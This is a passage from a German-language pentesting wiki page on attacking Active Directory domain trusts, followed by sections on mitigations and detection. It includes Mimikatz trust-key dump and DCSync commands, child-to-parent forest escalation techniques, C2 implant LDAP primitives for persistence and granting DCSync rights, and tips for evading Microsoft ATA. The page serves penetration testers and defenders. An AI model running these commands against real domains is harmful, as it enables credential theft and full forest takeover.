- **Externe Vertrauensstellungen**: Diese werden zwischen verschiedenen, nicht miteinander verbundenen Domänen eingerichtet und sind grundsätzlich nicht transitiv. Laut der [Dokumentation von Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>) sind externe Vertrauensstellungen nützlich, um auf Ressourcen in einer Domäne außerhalb der aktuellen Gesamtstruktur zuzugreifen, die nicht über eine Gesamtstrukturvertrauensstellung verbunden ist. Bei externen Vertrauensstellungen wird die Sicherheit durch SID-Filterung erhöht.
- **Stammstruktur-Vertrauensstellungen**: Diese Vertrauensstellungen werden automatisch zwischen der Stamm-Domäne der Gesamtstruktur und einer neu hinzugefügten Stammstruktur eingerichtet. Stammstruktur-Vertrauensstellungen kommen zwar nicht häufig vor, sind aber wichtig, um einer Gesamtstruktur neue Domänenstrukturen hinzuzufügen. So können diese einen eindeutigen Domänennamen beibehalten und wird die zweiseitige Transitivität gewährleistet. Weitere Informationen finden Sie im [Leitfaden von Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Gesamtstrukturvertrauensstellungen**: Dieser Typ der Vertrauensstellung ist eine transitive, zweiseitige Vertrauensstellung zwischen den Stamm-Domänen zweier Gesamtstrukturen und umfasst zur Verbesserung der Sicherheitsmaßnahmen auch SID-Filterung.
- **MIT-Vertrauensstellungen**: Diese Vertrauensstellungen werden mit Nicht-Windows-Kerberos-Domänen eingerichtet, die [RFC 4120](https://tools.ietf.org/html/rfc4120) entsprechen. MIT-Vertrauensstellungen sind etwas spezialisierter und eignen sich für Umgebungen, in denen eine Integration mit Kerberos-basierten Systemen außerhalb des Windows-Ökosystems erforderlich ist.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Weitere Unterschiede zwischen **Vertrauensbeziehungen**

- Eine Vertrauensstellung kann auch **transitiv** sein (A vertraut B, B vertraut C, also vertraut A C) oder **nicht transitiv**.
- Eine Vertrauensstellung kann als **bidirektionale Vertrauensstellung** (beide vertrauen einander) oder als **unidirektionale Vertrauensstellung** (nur einer vertraut dem anderen) eingerichtet werden.

### <span class="translation-source-anchor" id="attack-path"></span>Angriffspfad

1. **Ermitteln** der Vertrauensbeziehungen
2. Prüfen Sie, ob ein **Sicherheitsprinzipal** (Benutzer/Gruppe/Computer) **Zugriff** auf Ressourcen der **anderen Domäne** hat, etwa über ACE-Einträge oder durch die Mitgliedschaft in Gruppen der anderen Domäne. Suchen Sie nach **domänenübergreifenden Beziehungen** (die Vertrauensstellung wurde vermutlich zu diesem Zweck eingerichtet).
   1. Kerberoasting könnte in diesem Fall eine weitere Option sein.
3. **Kompromittieren** Sie die **Konten** , mit denen Sie sich über Domänen hinweg **weiterbewegen** können.

Angreifer können über drei primäre Mechanismen auf Ressourcen in einer anderen Domäne zugreifen:

- **Mitgliedschaft in lokalen Gruppen**: Sicherheitsprinzipale können lokalen Gruppen auf Computern hinzugefügt werden, beispielsweise der Gruppe „Administratoren“ auf einem Server, wodurch sie erhebliche Kontrolle über diesen Computer erhalten.
- **Mitgliedschaft in Gruppen einer fremden Domäne**: Sicherheitsprinzipale können auch Mitglied von Gruppen innerhalb der fremden Domäne sein. Die Wirksamkeit dieser Methode hängt jedoch von der Art der Vertrauensstellung und dem Geltungsbereich der Gruppe ab.
- **Access Control Lists (ACLs)**: Sicherheitsprinzipale können in einer **ACL** aufgeführt sein, insbesondere als Entitäten in **ACEs** innerhalb einer **DACL**, wodurch sie Zugriff auf bestimmte Ressourcen erhalten. Für alle, die sich eingehender mit den Funktionsweisen von ACLs, DACLs und ACEs beschäftigen möchten, ist das Whitepaper „[Ein Ass im Ärmel](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)“ eine unschätzbare Ressource.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Externe Benutzer/Gruppen mit Berechtigungen finden

Mit **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** können Sie fremde Sicherheitsprinzipale in der Domäne finden. Dabei handelt es sich um Benutzer/Gruppen aus einer **externen Domäne/einem externen Forest**.

Sie können dies in **BloodHound** oder mit PowerView überprüfen:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Berechtigungseskalation vom untergeordneten zur übergeordneten Gesamtstruktur

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Weitere Möglichkeiten, Vertrauensstellungen zwischen Domänen zu ermitteln:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Es gibt **2 vertrauenswürdige Schlüssel**, einen für _Child --> Parent_ und einen weiteren für _Parent_ --> _Child_.\
> Sie können den vom aktuellen Domänencontroller verwendeten Schlüssel mit folgendem Befehl anzeigen:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>SID-History-Injektion

Eskalieren Sie mit SID-History-Injektion über die missbrauchte Vertrauensstellung zum Enterprise-Administrator der untergeordneten/übergeordneten Domäne:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Beschreibbaren Configuration NC ausnutzen

Es ist entscheidend zu verstehen, wie sich der Configuration Naming Context (NC) ausnutzen lässt. Der Configuration NC dient in Active Directory (AD)-Umgebungen als zentrales Repository für Konfigurationsdaten einer Gesamtstruktur. Diese Daten werden auf jeden Domänencontroller (DC) innerhalb der Gesamtstruktur repliziert. Schreibbare DCs verwalten dabei eine beschreibbare Kopie des Configuration-NC. Um dies auszunutzen, benötigt man **SYSTEM-Berechtigungen auf einem DC**, vorzugsweise auf einem untergeordneten DC.

**GPO mit der Standortkonfiguration des Stamm-DC verknüpfen**

Der Sites-Container des Configuration-NC enthält Informationen zu den Standorten aller in die Domäne eingebundenen Computer innerhalb der AD-Gesamtstruktur. Mit SYSTEM-Berechtigungen auf einem beliebigen DC können Angreifer GPOs mit den Standorten des Stamm-DC verknüpfen. Dadurch kann die Stammdomäne potenziell kompromittiert werden, indem die auf diese Standorte angewendeten Richtlinien manipuliert werden.

Ausführliche Informationen finden Sie in der Forschung zu [SID-Filterung umgehen](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup> Für einen praktischen Site-Link-Workflow von einem untergeordneten DC aus siehe [domänenübergreifende GPO-Verknüpfung auf Standortebene](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Beliebiges gMSA in der Gesamtstruktur kompromittieren**

Ein Angriffsvektor besteht darin, privilegierte gMSAs innerhalb der Domäne ins Visier zu nehmen. Der KDS-Rootschlüssel, der für die Berechnung der Kennwörter von gMSAs erforderlich ist, wird im Configuration-NC gespeichert. Mit SYSTEM-Berechtigungen auf einem beliebigen DC ist es möglich, auf den KDS-Rootschlüssel zuzugreifen und die Kennwörter beliebiger gMSAs in der gesamten Gesamtstruktur zu berechnen.

Eine detaillierte Analyse und eine Schritt-für-Schritt-Anleitung finden Sie unter:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Ergänzender Angriff auf delegierte MSAs (BadSuccessor – Ausnutzen von Migrationsattributen):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Weitere externe Recherche: [Golden-gMSA-Trust-Angriffe](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Angriff durch Schemaänderung**

Diese Methode erfordert Geduld, da man auf die Erstellung neuer privilegierter AD-Objekte warten muss. Mit SYSTEM-Berechtigungen kann ein Angreifer das AD-Schema so ändern, dass ein beliebiger Benutzer die vollständige Kontrolle über alle Klassen erhält. Dies könnte zu unbefugtem Zugriff auf neu erstellte AD-Objekte und deren Kontrolle führen.

Weitere Informationen finden Sie unter [Trust-Angriffe durch Schemaänderungen](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**Von DA zu EA mit ADCS ESC5**

Die ADCS-ESC5-Schwachstelle zielt auf die Kontrolle über PKI-Objekte (Public Key Infrastructure) ab, um eine Zertifikatvorlage zu erstellen, die die Authentifizierung als beliebiger Benutzer innerhalb der Gesamtstruktur ermöglicht. Da sich PKI-Objekte im Configuration-NC befinden, ermöglicht die Kompromittierung eines beschreibbaren untergeordneten DC die Ausführung von ESC5-Angriffen.

Weitere Einzelheiten dazu finden Sie unter [Von DA zu EA mit ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> In Szenarien ohne ADCS kann der Angreifer die erforderlichen Komponenten einrichten, wie unter [Von Domänenadministratoren untergeordneter Domänen zu Unternehmensadministratoren eskalieren](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/) beschrieben.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Externe Domäne einer Gesamtstruktur – unidirektional (eingehend) oder bidirektional

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

In diesem Szenario **vertraut Ihre Domäne** einer externen Domäne, wodurch Sie **nicht näher bestimmte Berechtigungen** für diese erhalten. Sie müssen herausfinden, **welche Sicherheitsprinzipale Ihrer Domäne über welche Zugriffsrechte auf die externe Domäne verfügen** , und anschließend versuchen, diese auszunutzen:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Externe Domäne einer Gesamtstruktur – unidirektional (ausgehend)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

In diesem Szenario **Ihre Domäne** **vertraut** einem Sicherheitsprinzipal aus **anderen Domänen** einige **Berechtigungen** an.

Wenn jedoch eine **Domäne von der vertrauenden Domäne als vertrauenswürdig eingestuft wird** , **legt die vertrauenswürdige Domäne einen Benutzer an** , dessen **Name vorhersehbar ist** und dessen **Kennwort dem Kennwort der vertrauenswürdigen Domäne entspricht**. Das bedeutet, dass man **auf ein Benutzerkonto der vertrauenden Domäne zugreifen kann, um in die vertrauenswürdige Domäne zu gelangen** , sie aufzuzählen und eine weitere Rechteausweitung zu versuchen:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Eine weitere Möglichkeit, die vertrauenswürdige Domäne zu kompromittieren, besteht darin, eine [**SQL-Trusted-Verknüpfung**](abusing-ad-mssql.md#mssql-trusted-links) zu finden, die in der **entgegengesetzten Richtung** der Domänenvertrauensstellung eingerichtet wurde (was eher ungewöhnlich ist).

Eine weitere Möglichkeit, die vertrauenswürdige Domäne zu kompromittieren, besteht darin, auf einem Rechner zu warten, auf dem sich ein **Benutzer aus der vertrauenswürdigen Domäne anmelden kann** – und zwar per **RDP**. Anschließend könnte der Angreifer Code in den RDP-Sitzungsprozess einschleusen und von dort aus auf die **Ursprungsdomäne des Opfers zugreifen** .\
Wenn das **Opfer außerdem seine Festplatte eingebunden hat**, könnte der Angreifer über den Prozess der **RDP-Sitzung** **Hintertüren** im **Autostartordner der Festplatte** ablegen. Diese Technik wird **RDPInception** genannt.


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Maßnahmen gegen den Missbrauch von Domänenvertrauensstellungen

### <span class="translation-source-anchor" id="sid-filtering"></span>**SID-Filterung:**

- Das Risiko von Angriffen, bei denen das SID-History-Attribut über Forest-Vertrauensstellungen hinweg ausgenutzt wird, wird durch SID-Filterung gemindert, die standardmäßig für alle Vertrauensstellungen zwischen Forests aktiviert ist. Dem liegt die Annahme zugrunde, dass Vertrauensstellungen innerhalb eines Forests sicher sind, wobei gemäß der Position von Microsoft der Forest und nicht die Domäne als Sicherheitsgrenze gilt.
- Allerdings gibt es einen Haken: Die SID-Filterung kann Anwendungen und den Benutzerzugriff beeinträchtigen und wird deshalb gelegentlich deaktiviert.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Selektive Authentifizierung:**

- Bei Vertrauensstellungen zwischen Forests sorgt die selektive Authentifizierung dafür, dass Benutzer aus den beiden Forests nicht automatisch authentifiziert werden. Stattdessen benötigen Benutzer explizite Berechtigungen, um auf Domänen und Server innerhalb der vertrauenden Domäne oder des vertrauenden Forests zuzugreifen.
- Es ist wichtig zu beachten, dass diese Maßnahmen nicht vor der Ausnutzung des beschreibbaren Configuration Naming Context (NC) oder Angriffen auf das Vertrauenskonto schützen.

[**Weitere Informationen zu Domänenvertrauensstellungen auf ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>LDAP-basierter Missbrauch von Active Directory durch lokale Implantate

Die [LDAP-BOF-Sammlung](https://github.com/P0142/LDAP-Bof-Collection) implementiert bloodyAD-ähnliche LDAP-Primitiven als x64 Beacon Object Files neu, die vollständig innerhalb eines lokalen Implantats (z. B. Adaptix C2) ausgeführt werden. Operatoren kompilieren das Paket mit `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, laden `ldap.axs` und rufen anschließend `ldap <subcommand>` vom Beacon aus auf. Der gesamte Datenverkehr läuft über den aktuellen Anmeldesicherheitskontext über LDAP (389) mit Signierung/Siegelung oder LDAPS (636) mit automatischer Zertifikatsvertrauensstellung. Daher sind weder SOCKS-Proxys noch Datenträgerartefakte erforderlich.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>LDAP-Aufzählung auf Implantatseite

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` und `get-groupmembers` lösen Kurznamen und OU-Pfade in vollständige DNs auf und geben die entsprechenden Objekte aus.
- `get-object`, `get-attribute` und `get-domaininfo` rufen beliebige Attribute (einschließlich Sicherheitsdeskriptoren) sowie die Forest-/Domänenmetadaten von `rootDSE` ab.
- `get-uac`, `get-spn`, `get-delegation` und `get-rbcd` zeigen Kandidaten für Roasting-Angriffe, Delegierungseinstellungen und vorhandene Deskriptoren für [ressourcenbasierte eingeschränkte Delegierung](resource-based-constrained-delegation.md) direkt aus LDAP an.
- `get-acl` und `get-writable --detailed` analysieren die DACL und listen Trustees, Rechte (GenericAll/WriteDACL/WriteOwner/Attribut-Schreibrechte) sowie Vererbung auf. So werden unmittelbare Ziele für eine Rechteausweitung über ACLs sichtbar.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>LDAP-Schreibprimitive für Rechteausweitung und Persistenz

- BOFs zum Erstellen von Objekten (`add-user`, `add-computer`, `add-group`, `add-ou`) ermöglichen es dem Operator, neue Sicherheitsprinzipale oder Computerkonten überall dort vorzubereiten, wo OU-Berechtigungen vorhanden sind. Mit `add-groupmember`, `set-password`, `add-attribute` und `set-attribute` lassen sich Ziele direkt übernehmen, sobald Schreibrechte für Eigenschaften gefunden wurden.
- ACL-orientierte Befehle wie `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` und `add-dcsync` wandeln WriteDACL/WriteOwner für beliebige AD-Objekte in Kennwortrücksetzungen, die Kontrolle über Gruppenmitgliedschaften oder DCSync-Replikationsrechte um, ohne PowerShell-/ADSI-Artefakte zu hinterlassen. Die Gegenstücke `remove-*` entfernen eingeschleuste ACEs.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Delegierung, Kerberoasting und Kerberos-Missbrauch

- `add-spn`/`set-spn` machen einen kompromittierten Benutzer sofort für Kerberoasting anfällig; `add-asreproastable` (UAC-Umschaltung) markiert ihn für AS-REP-Roasting, ohne das Passwort anzutasten.
- Delegierungsmakros (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) ändern über den Beacon `msDS-AllowedToDelegateTo`, UAC-Flags oder `msDS-AllowedToActOnBehalfOfOtherIdentity`, und ermöglichen so Angriffspfade mit eingeschränkter bzw. uneingeschränkter Delegierung oder RBCD, ohne dass Remote PowerShell oder RSAT benötigt wird.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>sidHistory-Injektion, OU-Verschiebung und gezielte Gestaltung der Angriffsfläche

- `add-sidhistory` fügt der SID-Historie eines kontrollierten Sicherheitsprinzipals privilegierte SIDs hinzu (siehe [SID-History-Injektion](sid-history-injection.md)) und ermöglicht so die unauffällige Übernahme von Zugriffsrechten vollständig über LDAP/LDAPS.
- `move-object` ändert den DN bzw. die OU von Computern oder Benutzern. So kann ein Angreifer Objekte zunächst in den Geltungsbereich delegierter Rechte verschieben und anschließend `set-password`, `add-groupmember` oder `add-spn` verwenden. Unter [OU-Verschiebung und vererbte Rechte](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) finden Sie Informationen zu Verschiebeberechtigungen und Prüfungen der Vererbung.
- Eng gefasste Löschbefehle (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember` usw.) ermöglichen ein schnelles Zurücksetzen, nachdem der Operator Anmeldedaten oder Persistenzmechanismen erlangt hat, und minimieren so die Telemetrie.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD zu Azure und Azure zu AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Einige allgemeine Schutzmaßnahmen

[**Erfahren Sie hier mehr darüber, wie Sie Anmeldedaten schützen können.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Schutzmaßnahmen für Anmeldedaten**

- **Einschränkungen für Domänenadministratoren**: Es wird empfohlen, Domänenadministratoren die Anmeldung nur an Domänencontrollern zu gestatten und ihre Verwendung auf anderen Hosts zu vermeiden.
- **Berechtigungen von Dienstkonten**: Dienste sollten aus Sicherheitsgründen nicht mit Domänenadministratorrechten (DA) ausgeführt werden.
- **Zeitliche Begrenzung von Berechtigungen**: Bei Aufgaben, die DA-Rechte erfordern, sollte deren Dauer begrenzt werden. Dies lässt sich folgendermaßen erreichen: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Abwehr von LDAP-Relaying**: Überwachen Sie die Ereignis-IDs 2889/3074/3075 und erzwingen Sie anschließend LDAP-Signierung sowie LDAPS-Kanalbindung auf Domänencontrollern und Clients, um LDAP-MITM- bzw. Relay-Angriffe zu blockieren.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Protokollbasierte Fingerabdrücke von Impacket-Aktivitäten

Wenn Sie gängige AD-Angriffstechniken erkennen möchten, **verlassen Sie sich nicht ausschließlich auf vom Operator kontrollierte Artefakte** wie umbenannte Binärdateien, Dienstnamen, temporäre Batchdateien oder Ausgabepfade. Erstellen Sie eine Baseline dafür, wie legitime Windows-Clients [Kerberos](kerberos-authentication.md)-, [NTLM](../ntlm/README.md)-, SMB-, LDAP-, DCE/RPC- und WMI-Datenverkehr erzeugen, und suchen Sie dann nach **Implementierungsbesonderheiten** , die auch dann bestehen bleiben, wenn der Operator `psexec.py`, `wmiexec.py`, `dcomexec.py`, `atexec.py` oder `ntlmrelayx.py` bearbeitet.<sup>[[8]](#references)</sup>

- **Eigenständige Merkmale mit hoher Aussagekraft** (nach Abgleich mit Ihrer eigenen Baseline):
  - Authentifiziertes DCE/RPC mit `auth_context_id = 79231 + ctx_id`
  - Mit `0xff` gefülltes DCE/RPC-Authentifizierungs-Padding
  - LDAP-Kerberos-Binds, die ein rohes Kerberos-`AP-REQ` direkt in `mechToken` von SPNEGO platzieren
  - SMB2/3-Aushandlungsanfragen mit ASCII-artig wirkenden `ClientGuid`-Werten
  - WMI `IWbemLevel1Login::NTLMLogin` mit dem nicht standardmäßigen Namespace `//./root/cimv2`
  - Fest codierte Kerberos-Nonce-Werte
- **Besser als Korrelations-/Bewertungsmerkmale geeignet**:
  - Dünn besetzte oder doppelte Kerberos-Etype-Listen, ungewöhnliche oder fehlende `PA-DATA` oder eine TGS-REQ-Etype-Reihenfolge, die von der nativen Windows-Reihenfolge abweicht
  - NTLM-Type-1-Nachrichten ohne Versionsinformationen oder Type-3-Nachrichten mit leeren Hostnamen
  - Rohes NTLMSSP in DCE/RPC statt in SPNEGO, fehlende DCE/RPC-Verifizierungs-Trailer oder SPNEGO-/Kerberos-OID-Abweichungen
  - Mehrere dieser Merkmale desselben Hosts, Benutzers, derselben Sitzung oder desselben Zeitfensters sind weitaus aussagekräftiger als jedes einzelne schwache Feld
- **Als Anreicherung verwenden, nicht als eigenständige Warnmeldungen**:
  - Standarddateinamen, Ausgabepfade, zufällige Dienstnamen, temporäre Batchnamen, Standardcomputerkontonamen und tool-spezifische HTTP-/WebDAV-/RDP-/MSSQL-Zeichenfolgen
  - Diese lassen sich von Angreifern leicht ändern und eignen sich am besten dazu, zu erklären, warum ein protokollübergreifender Cluster verdächtig ist
- **Hinweise zum Betrieb**:
  - Einige dieser Signale erfordern entschlüsselten Datenverkehr, [PCAP-/Zeek-Parsing](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW oder Einblick in die Dienste
  - Vor der Umwandlung in Warnmeldungen mit Samba-/Linux-Clients, Appliances und älterer Software abgleichen
  - Erkennungen schrittweise von Anreicherungen über die Threat-Jagd bis hin zu Warnmeldungen weiterentwickeln, sobald das Vertrauen in die Baseline steigt

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Implementierung von Täuschungstechniken**

- Bei der Implementierung von Täuschungsmaßnahmen werden Fallen aufgestellt, etwa mit gefälschten Benutzern oder Computern, die Merkmale wie nicht ablaufende Kennwörter oder die Kennzeichnung als „Trusted for Delegation“ aufweisen. Ein detaillierter Ansatz umfasst das Erstellen von Benutzern mit bestimmten Rechten oder das Hinzufügen zu Gruppen mit hohen Berechtigungen.<sup>[[2]](#references)</sup>
- Ein praktisches Beispiel ist der Einsatz von Tools wie: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Weitere Informationen zur Bereitstellung von Täuschungstechniken finden Sie unter [Deploy-Deception auf GitHub](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Erkennen von Täuschungsmaßnahmen**

- **Bei Benutzerobjekten**: Verdächtige Anzeichen sind eine untypische ObjectSID, seltene Anmeldungen, das Erstellungsdatum und eine geringe Anzahl fehlgeschlagener Kennworteingaben.
- **Allgemeine Anzeichen**: Der Vergleich der Attribute potenzieller Köderobjekte mit denen echter Objekte kann Unstimmigkeiten aufdecken. Tools wie [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) können dabei helfen, solche Täuschungsmaßnahmen zu erkennen.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Umgehung von Erkennungssystemen**

- **Umgehung der Microsoft-ATA-Erkennung**:
  - **Benutzeraufzählung**: Vermeiden der Sitzungserfassung auf Domänencontrollern, um eine ATA-Erkennung zu verhindern.
  - **Ticket-Impersonation**: Die Verwendung von **aes** -Schlüsseln zur Ticketerstellung hilft, der Erkennung zu entgehen, da kein Downgrade auf NTLM erfolgt.
  - **DCSync-Angriffe**: Es wird empfohlen, die Ausführung auf einem Nicht-Domänencontroller vorzunehmen, um eine ATA-Erkennung zu vermeiden, da die direkte Ausführung auf einem Domänencontroller Warnmeldungen auslöst.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Ein Leitfaden zum Angriff auf Domänenvertrauensstellungen](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Vertrauensstellungen zur Täuschung in Active Directory fälschen](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [Vom Domänenadministrator zum Unternehmensadministrator](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [LDAP-BOF-Sammlung – In-Memory-LDAP-Toolkit für die Ausnutzung von Active Directory](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! NTLM-Hashes als Wortliste einsetzen](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF (NetExec-AD-Lab) – Piraten](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Impacket analysieren](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon – Onelogon: Übernahme von Active-Directory-Konten über Netlogon](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft – Verwalten der Änderungen an Netlogon-Sicherheitskanalverbindungen im Zusammenhang mit CVE-2020-1472](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Eine Reise zu vergessenen Nullsitzungs- und MS-RPC-Schnittstellen](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [SID-Filter als Sicherheitsgrenze zwischen Domänen? (Teil 4) – Forschung zur Umgehung der SID-Filterung](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [SID-Filter als Sicherheitsgrenze zwischen Domänen? (Teil 5) – Golden-GMSA-Vertrauensangriff – vom untergeordneten zur übergeordneten Domäne](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [SID-Filter als Sicherheitsgrenze zwischen Domänen? (Teil 6) – Vertrauensangriff durch Schemaänderung – vom untergeordneten zur übergeordneten Domäne](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [Vom Domänenadministrator zum Unternehmensadministrator mit ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [In 5 Minuten durch den Missbrauch von AD CS von Administratoren einer untergeordneten Domäne zu Unternehmensadministratoren aufsteigen – eine Fortsetzung](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [Ein ACE im Ärmel: Entwurf von DACL-Hintertüren für Active Directory](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Quellcode des NetExec-pre2k-Moduls](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema – Attribut msDS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf – HTB Pirate](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
